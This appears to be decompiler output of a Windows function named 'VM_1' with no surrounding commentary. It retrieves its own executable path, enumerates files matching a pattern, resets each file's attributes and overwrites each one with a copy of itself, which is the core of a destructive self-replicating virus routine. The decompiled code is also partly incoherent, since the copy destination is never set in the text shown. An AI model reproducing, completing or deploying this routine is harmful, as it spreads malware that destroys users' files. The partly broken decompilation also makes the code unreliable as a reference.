extern char g_6c2140;

int VM_1()
{
    unsigned int *v0;  // [bp-0x390]
    char v6;  // [bp-0x360]
    char v7;  // [bp-0x35c]
    char v8;  // [bp-0x330]
    char v9;  // [bp-0x10c]
    unsigned int v10;  // [bp-0x8]
    unsigned int *v12;  // eax
    unsigned int v14;  // eax
    unsigned int v15;  // eax

    v10 = 3141592654 ^ &v6;
    GetModuleFileNameW(NULL, &v9, 0x100);
    v12 = FindFirstFileW(&g_6c2140, &v7);
    v0 = v12;
    if (v12 == -1)
    {
        security_check_cookie(v10 ^ &v6);
        return 1;
    }
    SetFileAttributesW(&v8, 128);
    while (true)
    {
        CopyFileW(&v9, &v8, 0);
        v14 = FindNextFileW(v0, &v7);
        if (!v14)
            break;
        SetFileAttributesW(&v8, 128);
    }
    v15 = security_check_cookie(3141592654);
    return v15;
}
